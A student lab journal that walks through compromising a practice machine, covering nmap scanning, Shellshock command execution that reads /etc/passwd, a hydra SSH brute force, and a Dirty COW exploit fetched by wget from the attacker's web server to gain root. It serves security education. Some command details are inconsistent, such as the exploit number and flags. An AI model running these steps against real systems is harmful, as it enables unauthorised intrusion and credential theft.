## Introduction
For this week there was only one activity to exploit the machine called cupcake and eventually gain root access. 

Table of contents: 
- [Active Recon - Host discovery](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-4#active-recon---host-discovery)
- [nmaptocsv](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-4#nmaptocsv)
- [remote code execution](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-4#remote-code-execution)
- [Building a password list and brute force account](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-4#building-a-password-list-and-brute-force-account)
- [Privilege Escalation to Root](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-4#privilege-escalation-to-root)
- [Reflection](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-4#reflection)

## Active Recon - Host discovery

The first step of exploiting the machine is to first discover it. The passive recon phase has already concluded and the target found was the machine `cupcake.shire.local` located at the ip address `10.0.5.23`. Next an nmap scan was run with the `-A` and `-sV` flags used for version detection as well being a more verbose syn scan.
```
sudo nmap -sV 10.0.5.23 -A
```

![nmap-a](https://user-images.githubusercontent.com/61421800/135505577-a7d9d858-e896-4816-bc07-11315c1b276f.PNG)

From the results it was found that ports 22 and 80 were left open. On port 22 OpenSSH version 5.3 (protocol 2.0) was detected. On port 80 Apache version 2.2.15 (CentOS) was detected. From the apache version it suggested that the machine was running CentOS. To find the specific CentOS release it required more digging. First the apache version was quite old and the [centos vault](https://vault.centos.org/6.2/os/x86_64/Packages/) was utilized to check which release of centos shipped with apache version 2.2.15. Eventually it was found that CentOS version 6.2 shipped with httpd version 2.2.15. 

Next the tool `nmaptocsv` was used to output nmap output into the csv format. The package had to be installed with the following commands
```
sudo apt-get update
sudo apt install pip
sudo pip install nmaptocsv
```
![installing-nmaptocsv](https://user-images.githubusercontent.com/61421800/135508072-0b1ad15b-aa1d-4b74-b304-3133943c6703.PNG)

Another quick nmap scan was ran and and the results were sent to the file `10.0.5.23.txt`.  

```
sudo nmap -Pn -sV --top-ports=100 -oG 10.0.5.23.txt 10.0.5.23
```


## nmaptocsv
 
Then the nmap results were converted to csv format with the nmaptocsv command. This command the input file was specified to be `10.0.5.23.txt` and the delimiter was set on the `,` character. 
```
nmaptocsv -i 10.0.5.23.txt -d ","
```
![nmaptocvs-command](https://user-images.githubusercontent.com/61421800/135510417-67be9253-0689-499b-b324-f4861cbcedb6.PNG)

This output can then be copied and pasted into a google sheets docs, then formatted in a more human readable way as well. 

![Screenshot (14)](https://user-images.githubusercontent.com/61421800/135510707-78aaf04d-9ac1-4d39-87a5-825bbc261dab.png)

Clicking where it says "split text to columns will then separate the text to columns.

![nmaptocvs-sheets-](https://user-images.githubusercontent.com/61421800/135511080-d515aa84-fc72-4661-b305-1de86ba18bac.PNG)


## Remote Code Execution 
At this point lots of information about the target was gathered and it was time to start actually exploiting the box.

Then I navigated to the server's web page since port 80 was open. I noticed that there was nothing on the site except it had a link to `server status`

![browser-website](https://user-images.githubusercontent.com/61421800/135364898-0ce9b56e-91af-44a4-b108-b83eea6c913c.PNG)

When clicking on the link it brought up some info on status, although the output looked very similar to command outputs. Plus in the url said `cgi-bin` which provided valuable information for further exploiting. 

![browser-website-cgi-status](https://user-images.githubusercontent.com/61421800/135364895-a0a8fcc7-9423-4a20-9e30-9055c07673fe.PNG)

Doing a quick google search on `cgi-bin vulnerabilities`, revealed something called shellshock which would allow for remote code to be executed on the cupcake machine. With this information in mind nmap was used to exploit the box to find information on the target's kernel version, contents of the `/etc/passwd` file, results of running an `if config` command, and the actual bash script behind the status cgi.

First the command ran the nmap command as well as running the shellshock exploit and ran the `whoami command`

```
sudo nmap -sV 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23
```
![whoami](https://user-images.githubusercontent.com/61421800/135512317-a6b1939a-04cd-46d7-ba7f-a4cefa4ac35c.PNG)


Next the command `uname -a` was used and it was found that the specific kernel version including the major and minor release.
```
sudo nmap -sV 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -a" 10.0.5.23
```
![uname](https://user-images.githubusercontent.com/61421800/135512704-eb7626f1-b6fd-4c54-bf9a-7319e869c411.PNG)

Next the contents of `/etc/passwd` were read and printed to the screen. This lists out several users present on the system. One of them was `samwise`
```
sudo nmap -sV 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/passwd"  10.0.5.23 
```

![etc-passwd](https://user-images.githubusercontent.com/61421800/135513448-8d5d2b5a-cb73-45cb-bb63-43ecf190aeeb.PNG)



After that the actual bash code behind the status cgi was outputted to the screen.
```
sudo nmap -sV 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /var/www/cgi-bin/status"  10.0.5.23 
```
![cgi-bin-status](https://user-images.githubusercontent.com/61421800/135514071-37740fbd-0312-4208-b487-bdfc40a4eb9e.PNG)



Finally the network config information was found and outputted to the screen with the following command 
```
sudo nmap -sV 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /sbin/ifconfig" 10.0.5.23 
```

![ifconfig](https://user-images.githubusercontent.com/61421800/135514573-8cf59308-5d98-41ac-a641-d2dad88b445d.PNG)

## Building a password list and brute force account

As from the previous exploiting it was found that one of the users was called `samwise`. It is possible that the user has a weak password which could include the username in the password. With this in mind, the following command was used to build a possible password list. The results were then saved into the file `passwords.txt`
```
zcat /usr/share/wordlists/rockyou.txt.gz | grep -i samwise > passwords.txt
``` 
![samwise](https://user-images.githubusercontent.com/61421800/135514768-5a8928a1-610a-486d-9e44-17b3af77aa72.PNG)

Now that there is a password list the next step is to try crack the password for samwise. The tool hydra was used to find samwise's password
```
hydra -l samwise -p passwords.txt 10.0.5.23 -t 4 ssh
```

![hydra](https://user-images.githubusercontent.com/61421800/135515844-0bc85f0f-7cba-4530-a7ea-0bce15d0fa7b.PNG)

## Privilege Escalation to Root 

The samwise account can now be easily sshed into and next is to escalate to root privileges. For this method of privilege escalation it followed the video spoiler which utilizes an exploit from searchsploit which added a new user with admin privileges.

searchsploit was used to see all the current exploits for the current kernel release of the target. 
```
searchsploit Linux kernel 2.6
```  
![search-sploit](https://user-images.githubusercontent.com/61421800/135517538-006cee57-0205-4211-b610-5883fd2c8288.PNG)


The exploit used was 4039 and it was pulled down with the command
```
searchsploit -m 40839
```
![40839](https://user-images.githubusercontent.com/61421800/135517812-baafceb4-cc49-49f4-bd2c-3374aecc9e57.PNG)

This particular exploit will directly edit the /etc/passwd and will need to be cleaned up after the exploit. Next to actually move the exploit from the kali machine to the target is to create a webserver on kali then while in the samwise account, pull down the file. 

To create the webserver use the following command
```
python3 -m http.server 8086
```
![host-websever](https://user-images.githubusercontent.com/61421800/135518441-0f12959b-b256-4513-aeae-0db785a6ba03.PNG)


Then while in the samwise account the exploit file was downloaded with the wget command

```
wget 10.0.99.106:8086/40839.c -o cow  
```
Then gcc is used to run the exploit on the machine. 
```
gcc 40839.c -o cow -lpthread -lcrypt
```
Then when prompted enter a password. This password is for the new user created called `firefart`. This `firefart` user is apart of the root user and now I effectively have root access.

![firefart](https://user-images.githubusercontent.com/61421800/135554550-680b966a-6a2c-4280-9e58-0945856a72b4.PNG)


## Reflection

One of the biggest hurdles in this lab was when everyone got to the actual privilege escalation section and followed the video which required for the `/etc/passwd` file to be edited but this caused issues where only one person could be working on the exploitation so I had to wait for everyone else to do the activity before exploiting cupcake. As for what I didn't get the first time I didn't know that for checking what specific release of CentOS the machine used that I could use the centos vault as I didn't know that even existed. Also I had some trouble using the shell-shock exploit to run commands to find out the kernel version, and running commands. I had to figure out that to invoke the `ifconfig` command I had to specify the path which was `/sbin/ifconfig`. It also didn't help that for all the exploiting I used nmap which was very slow instead of using curl to get the same results which would have been faster.